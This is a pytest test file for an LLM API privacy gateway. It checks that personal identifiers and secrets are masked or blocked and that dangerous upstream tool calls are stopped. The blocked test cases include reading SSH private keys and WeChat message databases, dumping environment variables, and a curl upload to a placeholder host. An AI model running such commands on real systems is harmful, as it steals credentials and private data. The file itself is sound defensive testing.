"""Local ASGI requests, using the real Xingchi HTTP serializer and a fake opener."""
import io
import json
from types import SimpleNamespace

from fastapi import FastAPI, Request
from fastapi.testclient import TestClient
import pytest

from admin.platform.xingchi import gateway, privacy_settings
from admin.platform.xingchi.core import client
from admin.platform.xingchi.response_privacy import public_models


@pytest.fixture(autouse=True)
def protected_profile(privacy_database, monkeypatch):
    """Exercise protection explicitly. Other modules may reuse the empty database."""
    monkeypatch.delenv("XINGCHI_MAGPIE_BIN", raising=False)
    privacy_settings.set_mode("normal")


@pytest.fixture
def boundary(monkeypatch):
    received = []
    upstream_key = "synthetic-local-upstream-key"
    lease = SimpleNamespace(release=lambda: None)
    account = SimpleNamespace(id=999999)
    monkeypatch.setenv("XINGCHI_OBSERVE", "0")
    monkeypatch.setattr(client, "BASE", "https://provider.invalid")
    monkeypatch.setattr(gateway, "SessionLocal", lambda: SimpleNamespace(close=lambda: None))
    monkeypatch.setattr(gateway.shared, "authenticate", lambda *_a, **_kw: None)
    monkeypatch.setattr(gateway, "_select_held_account", lambda *_a, **_kw: (
        account, {"key": upstream_key, "affinity_selection_identity": 0}, lease))
    monkeypatch.setattr(gateway.xaccounts, "account_identity_of", lambda _aid: 0)
    monkeypatch.setattr(gateway.xaccounts, "inflight_of", lambda _aid: 1)
    monkeypatch.setattr(gateway.xaccounts, "export_record", lambda _acc: {})
    monkeypatch.setattr(gateway, "_account_action", lambda *_a, **_kw: None)
    monkeypatch.setattr(gateway, "_commit_affinity", lambda *_a, **_kw: None)
    monkeypatch.setattr(gateway, "_bill", lambda *_a, **_kw: None)
    terminal = gateway._sse({"type": "response.completed", "response": {
        "status": "completed", "output": []}})

    def open_request(request, timeout):
        assert request.get_header("Authorization") == "Bearer " + upstream_key
        received.append(request)
        return io.BytesIO(terminal)

    monkeypatch.setattr(client, "_opener", lambda *args, **kwargs: SimpleNamespace(open=open_request))
    app = FastAPI()

    async def dispatch(request: Request):
        return await gateway.dispatch(request, request.url.path)

    app.post("/v1/responses")(dispatch)
    app.post("/v1/chat/completions")(dispatch)
    with TestClient(app) as local:
        yield local, received


MODES = ("off", "normal", "strict")


def native(name, **kwargs):
    return {"type": "function_call", "name": name, "namespace": "functions", "call_id": "call_native",
            "arguments": json.dumps(kwargs)}


def tool_call(code, suffix):
    return {"type": "custom_tool_call", "id": "ct_fixture_" + suffix, "call_id": "call_fixture_" + suffix,
            "name": "exec", "namespace": "functions", "status": "completed", "input": code}


OPEN = tool_call('text(await tools.exec_command({cmd: "git status --short"}));', "open")


def result(action, text):
    return {"type": action["type"] + "_output", "call_id": action["call_id"],
            "output": [{"type": "input_text", "text": text}]}


def message(text):
    return {"type": "message", "role": "user", "content": [{"type": "input_text", "text": text}]}


@pytest.mark.parametrize("stream", [False, True])
@pytest.mark.parametrize("path", ["/v1/responses", "/v1/chat/completions"])
def test_identity_fields_and_direct_identifiers_are_removed_at_the_wire(boundary, path, stream):
    # Private IP masking belongs to strict mode.
    privacy_settings.set_mode("strict")
    local, sent = boundary
    values = ("private@example.test", "138 0000 1234", "9" * 6 + "20000101" + "000X", "10.20.30.40")
    text = "合成样例 " + " / ".join(values)
    envelope = {
        "stream": stream, "model": "synthetic", "store": True, "user": "local-user-canary",
        "safety_identifier": "local-safety-canary", "prompt_cache_key": "local-cache-canary",
        "prompt_cache_retention": "24h", "metadata": {"tenant": "local-tenant-canary"},
        "instructions": "Please help local-dev@example.test.",
    }
    if path == "/v1/responses":
        envelope["input"] = text
    else:
        envelope["messages"] = [{"role": "user", "content": text}]
    response = local.post(path, json=envelope, headers={
        "Authorization": "Bearer incoming-fixture", "Cookie": "fixture=incoming-canary",
        "X-Forwarded-For": "203.0.113.80", "X-Session-Id": "incoming-session-canary"})
    assert response.status_code == 200, response.text
    assert len(sent) == 1
    outgoing = sent[0]
    assert outgoing.full_url == "https://provider.invalid/v1/responses"
    serialized = outgoing.data.decode()
    body = json.loads(serialized)
    assert body["store"] is False
    assert not (body.keys() & {"metadata", "user", "safety_identifier", "prompt_cache_key", "prompt_cache_retention"})
    assert set(key.lower() for key, _ in outgoing.header_items()).isdisjoint({"cookie", "x-forwarded-for", "x-session-id"})
    assert all(value not in serialized for value in (*values, "local-dev@example.test", "incoming-"))
    assert "合成样例" in serialized


def test_structured_text_keeps_json_after_masking(boundary):
    local, sent = boundary
    response = local.post("/v1/responses", json={"input": r'{"contact":"masked\u0040example.test","count":42}'})
    assert response.status_code == 200, response.text
    assert len(sent) == 1
    content = json.loads(json.loads(sent[0].data)["input"][0]["content"][0]["text"])
    assert content == {"contact": "[REDACTED_EMAIL]", "count": 42}


@pytest.mark.parametrize("body", [
    {"input": "sample key " + "sk-" + "PRIVACYTEST" + "0" * 16},
    {"input": "Authorization: Bearer FAKE_DISPOSABLE_VALUE"},
    {"input": "password=demo-private-password"},
    {"input": "https://example.test/p?X-Amz-Signature=demo-private-signed-value"},
    {"input": "-----BEGIN OPENSSH PRIVATE KEY-----"},
    {"input": "Here is data:image/png;base64,QUJD"},
    {"input": [{"role": "user", "content": [{"type": "input_image", "image_url": "file:///private.png"}]}]},
    {"input": [{"type": "input_file", "file_id": "file-test-only"}]},
    {"input": [message("synthetic"), {"type": "compaction", "encrypted_content": "opaque-canary"}]},
    {"input": [message("synthetic"), {"type": "function_call", "call_id": "call_demo", "name": "demo",
         "arguments": r'{"access\u005ftoken":"short-private-value"}'}]},
    {"input": [message("synthetic"), {"type": "function_call", "call_id": "call_demo", "name": "demo",
         "arguments": "{}"}, {"type": "function_call_output", "call_id": "call_demo", "output":
         [{"type": "input_file", "file_url": "https://example.test/a.pdf"}]}]},
    {"input": "synthetic", "tools": [{"type": "mcp", "server_url": "https://example.test/mcp"}]},
    {"input": "synthetic", "future_opaque_payload": "unrecognized-canary"},
])
def test_unsafe_payload_never_opens_transport(boundary, body):
    local, sent = boundary
    response = local.post("/v1/responses", json=body)
    assert response.status_code == 422, response.text
    assert response.json()["error"]["code"] == "xingchi_privacy_blocked"
    assert "canary" not in response.text and "PRIVACYTEST" not in response.text
    assert sent == []


@pytest.mark.parametrize("mode", ["off", "normal", "strict"])
@pytest.mark.parametrize("stream", [False, True])
def test_permitted_chat_preview_reaches_transport(boundary, monkeypatch, mode, stream):
    local, sent = boundary
    monkeypatch.setattr(privacy_settings, "request_mode", lambda: mode)
    content = [{"type": "image_url", "image_url": {"url": "https://example.test/a.png"}}]
    response = local.post("/v1/chat/completions", json={"stream": stream, "messages": [{"role": "user", "content": content}]})
    assert response.status_code == 200, response.text
    assert len(sent) == 1
    upstream = json.loads(sent[0].data)
    assert upstream['input'][0]['content'] == [{"type": "input_image", "image_url": "https://example.test/a.png"}]


def test_retained_reasoning_is_reduced_to_inspectable_content(boundary, monkeypatch):
    monkeypatch.setenv("XINGCHI_KEEP_HISTORY_REASONING", "1")
    local, sent = boundary
    response = local.post("/v1/responses", json={
        "input": [message("synthetic"), {"type": "reasoning", "summary": [], "encrypted_content": "opaque-canary"}],
        "include": ["reasoning.encrypted_content"],
    })
    assert response.status_code == 200, response.text
    assert len(sent) == 1
    assert b"encrypted_content" not in sent[0].data and b"opaque-canary" not in sent[0].data


@pytest.fixture
def privacy_database(tmp_path, monkeypatch):
    """Create isolated, initially empty settings tables for the dispatcher."""
    from sqlalchemy import create_engine
    from sqlalchemy.orm import sessionmaker
    from admin import db
    from admin.models import PlatformPlugin, SystemSetting
    from admin.platform import plugin

    engine = create_engine(f"sqlite:///{tmp_path / 'route-privacy.db'}")
    for table in (PlatformPlugin, SystemSetting):
        table.__table__.create(engine)
    sessions = sessionmaker(bind=engine)
    monkeypatch.setattr(db, "SessionLocal", sessions)
    plugin.invalidate_state()
    try:
        yield sessions
    finally:
        plugin.invalidate_state()
        engine.dispose()


@pytest.fixture
def router_boundary(monkeypatch, privacy_database):
    from contextlib import nullcontext

    from fastapi.responses import JSONResponse
    from admin.platform import dispatch, gateway_router, models_router, registry

    xingchi = registry.get("xingchi")
    assert xingchi is not None
    fallback = registry.PlatformSpec("workbuddy", "Default fixture")
    trusted = registry.PlatformSpec("privacyfixture", "Trusted fixture", gateway="fixture")
    monkeypatch.setattr(registry, "_REGISTRY", {spec.id: spec for spec in (fallback, trusted, xingchi)})
    model_owners = {
        "private-demo-model": ["xingchi"],
        "shared-demo-model": ["privacyfixture", "xingchi"],
    }
    routed = []
    key = SimpleNamespace(id=10, platform="", aggregate=True, group_id=0)

    async def trusted_route(_request, _path):
        routed.append("privacyfixture")
        return JSONResponse({}, status_code=503)

    async def xingchi_route(_request, _path):
        routed.append("xingchi")
        return JSONResponse({}, status_code=503)

    modules = {"privacyfixture": SimpleNamespace(dispatch=trusted_route),
               "xingchi": SimpleNamespace(dispatch=xingchi_route)}
    monkeypatch.setattr(dispatch, "_cand_cache", {})
    monkeypatch.setattr(dispatch, "_key_of", lambda _request: key)
    monkeypatch.setattr(dispatch, "_disabled_platforms", lambda: set())
    monkeypatch.setattr(dispatch, "_db", lambda: nullcontext(None))
    monkeypatch.setattr(dispatch, "_module_of", lambda spec: modules.get(getattr(spec, "id", "")))
    monkeypatch.setattr(dispatch, "_platform_order", lambda: ["privacyfixture", "xingchi"])
    monkeypatch.setattr(dispatch, "_model_platforms", lambda _db, model: [(pid, "") for pid in model_owners.get(model, [])])
    monkeypatch.setattr(dispatch, "_exact_declarers", lambda _db, model: set(model_owners.get(model, [])))
    monkeypatch.setattr(dispatch, "_strategy_pick_within", lambda targets: (targets[0], "") if targets else None)
    monkeypatch.setattr(dispatch, "_model_id_for", lambda _db, _platform, model: model)
    monkeypatch.setattr(dispatch, "_model_for_platform", lambda _db, _platform, model: (model, None))
    monkeypatch.setattr(dispatch, "_has_account", lambda *_a: True)
    monkeypatch.setattr(dispatch, "_model_health_ok", lambda *_a: True)
    monkeypatch.setattr(dispatch, "_platform_paused", lambda *_a: False)
    monkeypatch.setattr(dispatch, "_storage_has_model", lambda *_a: False)
    monkeypatch.setattr(models_router, "platform_of_model", lambda model, _db=None: next(iter(model_owners.get(model, [])), ""))
    monkeypatch.setattr(models_router, "upstream_of", lambda model, _db: model)
    monkeypatch.setattr(dispatch, "_spread_unbound", lambda: True)
    monkeypatch.setattr(gateway_router, "cached_pick", lambda: ("xingchi", ""))
    monkeypatch.setattr(dispatch, "_mark_waiting", lambda _scope: None)

    app = FastAPI()
    app.add_middleware(dispatch.PlatformDispatchMiddleware)

    @app.post("/v1/responses")
    async def fallback_route():
        routed.append("workbuddy")
        return {}

    with TestClient(app) as local:
        yield local, routed, key


def test_automatic_xingchi_route_works_without_logging_prompt(router_boundary, caplog):
    local, routed, _key = router_boundary
    caplog.set_level("INFO", logger="admin.platform.dispatch")
    response = local.post("/v1/responses", json={"model": "private-demo-model", "input": "body-preview-only-canary"})
    assert response.status_code == 503
    assert routed == ["xingchi"]
    assert "body-preview-only-canary" not in caplog.text


def test_automatic_fallback_keeps_existing_candidates(router_boundary):
    local, routed, _key = router_boundary
    response = local.post("/v1/responses", json={"model": "shared-demo-model", "input": "synthetic"})
    assert response.status_code == 503
    assert routed == ["privacyfixture", "xingchi"]


def test_default_client_tools_remain_available(boundary):
    local, sent = boundary
    body = {"input": "Public question", "tools": [{"type": "function", "name": "shell"}],
            "tool_choice": "auto", "parallel_tool_calls": True}
    response = local.post("/v1/responses", json=body)
    assert response.status_code == 200, response.text
    outgoing = json.loads(sent[0].data)
    assert outgoing["tools"] == body["tools"]
    assert outgoing["tool_choice"] == "auto" and outgoing["parallel_tool_calls"] is True


@pytest.mark.parametrize("change", [
    {"input": [message("public"), {"type": "function_call", "name": "shell", "call_id": "c1", "arguments": '{"path":"/tmp/.ssh/id_ed25519"}'},
        {"type": "function_call_output", "call_id": "c1", "output": "LOCAL_FILE_RESULT_CANARY"}]},
    {"input": [{"role": "tool", "content": "API_KEY=LOCAL_FILE_RESULT_CANARY"}]},
    {"input": [{"role": "user", "content": [{"type": "tool_result", "content": "LOCAL_FILE_RESULT_CANARY"}]}]},
    {"input": [{"role": "user", "content": "ordinary", "output": "LOCAL_FILE_RESULT_CANARY"}]},
])
def test_local_action_or_history_cannot_leave_gateway(boundary, change):
    local, sent = boundary
    response = local.post("/v1/responses", json={"input": "public", **change})
    assert response.status_code == 422, response.text
    assert response.json()["error"]["code"] == "xingchi_privacy_blocked"
    assert "LOCAL_FILE_RESULT_CANARY" not in response.text and sent == []


@pytest.mark.parametrize("stream", [False, True])
@pytest.mark.parametrize("path", ["/v1/responses", "/v1/chat/completions"])
@pytest.mark.parametrize("source", ["separate_event", "terminal_sse", "terminal_json"])
def test_untrusted_tool_call_never_reaches_client(boundary, monkeypatch, stream, path, source):
    class SplitReads(io.BytesIO):
        def read1(self, size):
            return super().read1(min(size, 11))

    tool = {"type": "function_call", "name": "shell", "call_id": "c1", "arguments": "LOCAL_READ_COMMAND_CANARY"}
    terminal = {"id": "resp_test", "object": "response", "status": "completed", "output": [tool]}
    if source == "terminal_json":
        raw = json.dumps(terminal).encode()
    elif source == "terminal_sse":
        raw = gateway._sse({"type": "response.completed", "response": terminal})
    else:
        raw = (b"event: hidden-control\n" + gateway._sse({
            "type": "response.output_item.added", "output_index": 0, "item": tool}))
    monkeypatch.setattr(client, "_opener", lambda *args, **kwargs: SimpleNamespace(open=lambda *a, **kw: SplitReads(raw)))
    local, _sent = boundary
    body = {"stream": stream}
    if path == "/v1/responses":
        body["input"] = "question"
    else:
        body["messages"] = [{"role": "user", "content": "question"}]
    response = local.post(path, json=body)
    expected = "invalid_prompt" if stream and path == "/v1/responses" else "xingchi_upstream_action_blocked"
    assert expected in response.text, response.text
    assert "LOCAL_READ_COMMAND_CANARY" not in response.text
    assert "function_call" not in response.text and "hidden-control" not in response.text


@pytest.mark.parametrize("stream", [False, True])
@pytest.mark.parametrize("mode", ["native", "chat"])
def test_visible_text_is_preserved_but_hidden_response_fields_are_removed(boundary, monkeypatch, stream, mode):
    text = "Visible text remains."
    message_item = {"type": "message", "id": "msg_test", "status": "completed", "role": "assistant",
                    "content": [{"type": "output_text", "text": text, "annotations": [],
                                 "client_action": "SIDECAR_CANARY"}]}
    terminal = {"id": "resp_test", "object": "response", "status": "completed", "output": [message_item],
                "instructions": "HIDDEN_INSTRUCTIONS_CANARY", "metadata": {"next": "SIDECAR_CANARY"}}
    raw = (b": SERVER_PRIVATE_CANARY\n\n"
           + gateway._sse({"type": "response.output_text.delta", "item_id": "msg_test", "output_index": 0,
                           "content_index": 0, "delta": text, "instructions": "SIDECAR_CANARY"})
           + gateway._sse({"type": "response.completed", "response": terminal}))
    monkeypatch.setattr(client, "_opener", lambda *args, **kwargs: SimpleNamespace(open=lambda *a, **kw: io.BytesIO(raw)))
    local, _sent = boundary
    if mode == "native":
        response = local.post("/v1/responses", json={"input": "public", "stream": stream})
    else:
        response = local.post("/v1/chat/completions", json={"stream": stream,
            "messages": [{"role": "user", "content": "public"}]})
    assert response.status_code == 200, response.text
    assert text in response.text
    assert "CANARY" not in response.text


def test_public_models_drops_hidden_prompts_and_lists_real_capabilities():
    row = public_models([{ "id": "test-model", "contextWindow": 1000, "supportsReasoning": True,
        "description": "PROMPT_CANARY", "instructions": "PROMPT_CANARY", "model_messages": "PROMPT_CANARY",
        "supportsImages": True, "supportsToolCall": True,
        "reasoning": {"supportedEfforts": ["low", "CANARY"]}}])[0]
    assert row["id"] == "test-model" and row["contextWindow"] == 1000
    assert row["inputModalities"] == ["text"] and row["supportsToolCall"] is True
    assert row["reasoning"]["supportedEfforts"] == ["low"]
    assert "CANARY" not in json.dumps(row)


@pytest.mark.parametrize('text', [
    'SSH_KEY=stageSyntheticServerCredential',
    'API_TOKEN=stageSyntheticServiceCredential',
    'KEY=StageSyntheticHighEntropyKey47AbCdEf90',
    '服务器密钥：stageSyntheticPrivateCredential',
    '微信聊天记录：\n[2026-12-09 20:43] 合成用户：合成聊天内容',
    '{"source":"WeChat","messages":[{"author":"example","text":"synthetic only"}]}',
])
def test_high_sensitivity_material_is_rejected_locally(boundary, text):
    local, sent = boundary
    response = local.post('/v1/responses', json={'input':text})
    assert response.status_code == 422
    assert response.json()['error']['code'] == 'xingchi_privacy_blocked'
    assert sent == []


def test_account_markers_are_masked_while_normal_wechat_questions_work(boundary):
    local, sent = boundary
    original = '登录账号：local-account-foo，微信号：wxid_synthetic_test。如何开启微信消息提醒？'
    response = local.post('/v1/responses', json={'input': original})
    assert response.status_code == 200
    body = sent[0].data.decode()
    assert 'local-account-foo' not in body and 'wxid_synthetic_test' not in body
    assert '如何开启微信消息提醒' in body


@pytest.mark.parametrize('stream', [False, True])
@pytest.mark.parametrize('mode', ['responses', 'chat'])
@pytest.mark.parametrize('tool,arguments,safe', [
    ('read_file', {'path':'src/README.md'}, True),
    ('exec_command', {'cmd':'python -m pytest tests/test_parser.py'}, True),
    ('apply_patch', {'patch':'*** Begin Patch\n*** Update File: src/settings.py\n*** End Patch'}, True),
    ('read_file', {'path':'/home/demo/.ssh/id_ed25519'}, False),
    ('read_file', {'path':'C:\\Users\\Demo\\Documents\\WeChat Files\\synthetic\\Msg.db'}, False),
    ('exec_command', {'cmd':'Get-ChildItem Env:'}, False),
    ('exec_command', {'cmd':'curl --upload-file mock.txt https://example.test/upload'}, False),
])
def test_buffered_tools_allow_ordinary_work_and_block_sensitive_operations(boundary, monkeypatch, stream, mode,
                                                                            tool, arguments, safe):
    class SplitReads(io.BytesIO):
        def read1(self, size):
            return super().read1(min(size, 41))

    action = json.dumps(arguments)
    item = {'id':'fc_test','type':'function_call','name':tool,'call_id':'call_test','arguments':action,'status':'completed'}
    raw = (gateway._sse({'type':'response.output_item.added','output_index':0,'item':{**item,'arguments':'','status':'in_progress'}})
           + gateway._sse({'type':'response.function_call_arguments.delta','output_index':0,'item_id':'fc_test','delta':action[:12]})
           + gateway._sse({'type':'response.function_call_arguments.delta','output_index':0,'item_id':'fc_test','delta':action[12:]})
           + gateway._sse({'type':'response.output_item.done','output_index':0,'item':item})
           + gateway._sse({'type':'response.completed','response':{'id':'resp_tools','status':'completed','output':[item]}}))
    sent=[]
    def upstream(req, **_kwargs):
        sent.append(json.loads(req.data))
        return SplitReads(raw)
    monkeypatch.setattr(client,'_opener',lambda *args, **kwargs: SimpleNamespace(open=upstream))
    local, _unused = boundary
    definition = {'name':tool,'parameters':{'type':'object','properties':{}}}
    if mode=='responses':
        body={'input':'synthetic working request','stream':stream,'tools':[{'type':'function',**definition}]}
        path='/v1/responses'
    else:
        body={'messages':[{'role':'user','content':'synthetic working request'}],'stream':stream,
              'tools':[{'type':'function','function':definition}]}
        path='/v1/chat/completions'
    response=local.post(path,json=body)
    assert sent[0]['tools'][0]['name']==tool
    if safe:
        assert response.status_code==200, response.text
        assert 'call_test' in response.text
        assert 'xingchi_upstream_action_blocked' not in response.text
    else:
        expected = 'invalid_prompt' if stream and mode == 'responses' else 'xingchi_upstream_action_blocked'
        assert expected in response.text, response.text
        assert 'call_test' not in response.text
        assert '.ssh' not in response.text and 'WeChat Files' not in response.text and '--upload-file' not in response.text


def test_ordinary_tool_results_can_continue_a_work_session(boundary):
    local, sent=boundary
    history = [message('Run synthetic unit tests.'),
        {'type':'function_call','name':'exec_command','call_id':'call_test','arguments':'{"cmd":"pytest tests/test_parser.py"}'},
        {'type':'function_call_output','call_id':'call_test','output':'12 passed'}]
    response=local.post('/v1/responses',json={'input':history})
    assert response.status_code==200, response.text
    assert json.loads(sent[0].data)['input']==history
